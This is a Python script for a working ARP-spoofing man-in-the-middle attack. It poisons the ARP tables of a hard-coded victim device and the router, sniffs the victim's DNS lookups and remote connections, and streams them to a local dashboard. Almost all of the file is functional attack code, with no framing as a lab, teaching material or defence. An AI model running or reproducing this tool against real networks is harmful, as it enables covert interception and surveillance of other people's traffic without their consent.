"""
MITM Dashboard — Sniffer (web version)
========================================
Install:
    pip install scapy requests

Run (admin required):
    python arp_spoof_web.py

Make sure server.py is already running.
"""

import threading
import time
import socket
import logging
import os
import sys
import ipaddress
from datetime import datetime
import requests
from scapy.all import ARP, Ether, srp, send, sniff, IP, conf
from scapy.layers.dns import DNSQR, DNS
# -------------------- CONFIG --------------------
VICTIM_IP      = "10.17.20.77"
ROUTER_IP      = "10.17.0.1"
SPOOF_INTERVAL = 2
SERVER_URL     = "http://localhost:5000/update"

# Change to your actual interface name if needed
# Windows examples: "Wi-Fi", "Ethernet"
# Linux examples:   "eth0", "wlan0"
conf.iface = "Wi-Fi"

# -------------------- SETTINGS --------------------
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
conf.verb = 0

# -------------------- STATE --------------------
seen_domains = set()
seen_ips     = set()
spoof_count  = 0
packet_count = 0
start_time   = None

lock        = threading.Lock()
stop_event  = threading.Event()

# Async DNS resolve queue so it never blocks the packet thread
_resolve_queue = []
_resolve_lock  = threading.Lock()

# -------------------- HELPERS --------------------
def clear():
    os.system("cls" if os.name == "nt" else "clear")

def now():
    return datetime.now().strftime("%H:%M:%S")

def post(data):
    try:
        requests.post(SERVER_URL, json=data, timeout=1)
    except Exception as e:
        print(f"POST ERROR: {e}")

def is_private(ip):
    """Return True for RFC-1918 / loopback / link-local addresses."""
    try:
        return ipaddress.ip_address(ip).is_private
    except ValueError:
        return True   # malformed → skip

def get_mac(ip):
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    ans = srp(pkt, timeout=3, verbose=False)[0]
    return ans[0][1].hwsrc if ans else None

# -------------------- ASYNC REVERSE DNS --------------------
def _resolve_worker():
    """Background thread: resolves IPs and posts results without blocking sniff."""
    while not stop_event.is_set():
        job = None
        with _resolve_lock:
            if _resolve_queue:
                job = _resolve_queue.pop(0)

        if job:
            ip, service = job
            try:
                hostname = socket.gethostbyaddr(ip)[0]
            except Exception:
                hostname = ip

            label = hostname if hostname != ip else ip
            print(f"[{now()}] 📡 {label}{f'  [{service}]' if service else ''}")

            post({
                "kind": "traffic",
                "time": now(),
                "type": "IP",
                "dest": f"{label}{f' [{service}]' if service else ''}"
            })
        else:
            time.sleep(0.05)

def enqueue_resolve(ip, service):
    with _resolve_lock:
        _resolve_queue.append((ip, service))

# -------------------- IP TAGGING --------------------
IP_MAP = {
    "99.86.":   "AWS CloudFront",
    "18.155.":  "AWS CloudFront",
    "18.164.":  "AWS CloudFront",
    "52.":      "AWS",
    "54.":      "AWS",
    "3.":       "AWS EC2",
    "15.":      "AWS EC2",
    "35.":      "Google Cloud",
    "34.":      "Google Cloud",
    "142.250.": "Google",
    "142.251.": "Google",
    "172.217.": "Google",
    "13.107.":  "Microsoft",
    "20.":      "Azure",
    "40.":      "Azure",
}

def tag_ip(ip):
    for prefix, name in IP_MAP.items():
        if ip.startswith(prefix):
            return name
    return ""

# -------------------- ARP SPOOF --------------------
def spoof(target_ip, spoof_ip, target_mac):
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip), verbose=False)

def restore(target_ip, source_ip):
    t_mac = get_mac(target_ip)
    s_mac = get_mac(source_ip)
    if t_mac and s_mac:
        send(
            ARP(op=2, pdst=target_ip, hwdst=t_mac, psrc=source_ip, hwsrc=s_mac),
            count=5, verbose=False
        )

def spoof_loop(v_mac, r_mac):
    global spoof_count

    while not stop_event.is_set():
        spoof(VICTIM_IP, ROUTER_IP, v_mac)
        spoof(ROUTER_IP, VICTIM_IP, r_mac)

        with lock:
            spoof_count += 2

        elapsed = int(time.time() - start_time)

        post({
            "kind":    "stats",
            "arp":     spoof_count,
            "packets": packet_count,
            "domains": len(seen_domains),
            "ips":     len(seen_ips),
            "elapsed": elapsed,
        })

        time.sleep(SPOOF_INTERVAL)

# -------------------- PACKET PROCESSOR --------------------
def process_packet(pkt):
    global packet_count

    with lock:
        packet_count += 1

    # ── DNS ──────────────────────────────────────────────────────
    # FIX 1: moved IP layer check to top so src/dst exist before use
    if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
        try:
            domain = pkt[DNSQR].qname.decode(errors="ignore").rstrip(".")

            if not domain:
                return
            if domain.endswith(".local") or domain.endswith(".arpa"):
                return

            with lock:
                if domain in seen_domains:
                    return
                seen_domains.add(domain)

            print(f"[{now()}] 🌐 {domain}")

            post({
                "kind": "traffic",
                "time": now(),
                "type": "DNS",
                "dest": domain,
            })
        except Exception:
            pass
        return   # don't fall through to IP handler for DNS packets

    # ── IP ───────────────────────────────────────────────────────
    if not pkt.haslayer(IP):
        return

    src = pkt[IP].src
    dst = pkt[IP].dst

    # Only care about packets involving the victim
    if VICTIM_IP not in (src, dst):
        return

    # FIX 2: track the *remote* end — whichever side isn't the victim
    remote = dst if src == VICTIM_IP else src

    # FIX 3: skip private / RFC-1918 addresses (router, LAN noise, etc.)
    if is_private(remote):
        return

    with lock:
        if remote in seen_ips:
            return
        seen_ips.add(remote)

    service = tag_ip(remote)

    # FIX 4: offload reverse DNS to background thread — never blocks sniff
    enqueue_resolve(remote, service)

# -------------------- MAIN --------------------
def main():
    global start_time

    clear()

    print("\nMITM Web Sniffer")
    print("----------------------------")
    print(f"Victim    : {VICTIM_IP}")
    print(f"Router    : {ROUTER_IP}")
    print(f"Interface : {conf.iface}")
    print("Dashboard : http://localhost:5000")
    print("----------------------------\n")

    # Verify server is up
    try:
        requests.get("http://localhost:5000", timeout=3)
    except Exception:
        print("❌ Server not running — start server.py first.")
        sys.exit(1)

    print("Resolving MACs...")

    v_mac = get_mac(VICTIM_IP)
    r_mac = get_mac(ROUTER_IP)

    if not v_mac:
        print("❌ Cannot find victim MAC. Is the device online?")
        sys.exit(1)

    if not r_mac:
        print("❌ Cannot find router MAC.")
        sys.exit(1)

    print(f"Victim MAC : {v_mac}")
    print(f"Router MAC : {r_mac}\n")

    start_time = time.time()

    # Notify dashboard
    post({
        "kind":       "ready",
        "victim_ip":  VICTIM_IP,
        "router_ip":  ROUTER_IP,
        "victim_mac": v_mac,
        "router_mac": r_mac,
    })

    # Start background threads
    threading.Thread(target=spoof_loop,    args=(v_mac, r_mac), daemon=True).start()
    threading.Thread(target=_resolve_worker,                     daemon=True).start()

    try:
        # FIX 5: capture both plain IP *and* UDP/53 (DNS) packets
        sniff(
            filter="ip or udp port 53",
            iface=conf.iface,
            prn=process_packet,
            store=False,
        )
    except KeyboardInterrupt:
        pass

    stop_event.set()

    print("\nRestoring network...")
    restore(VICTIM_IP, ROUTER_IP)
    restore(ROUTER_IP, VICTIM_IP)
    print("Done.")

# -------------------- RUN --------------------
if __name__ == "__main__":
    main()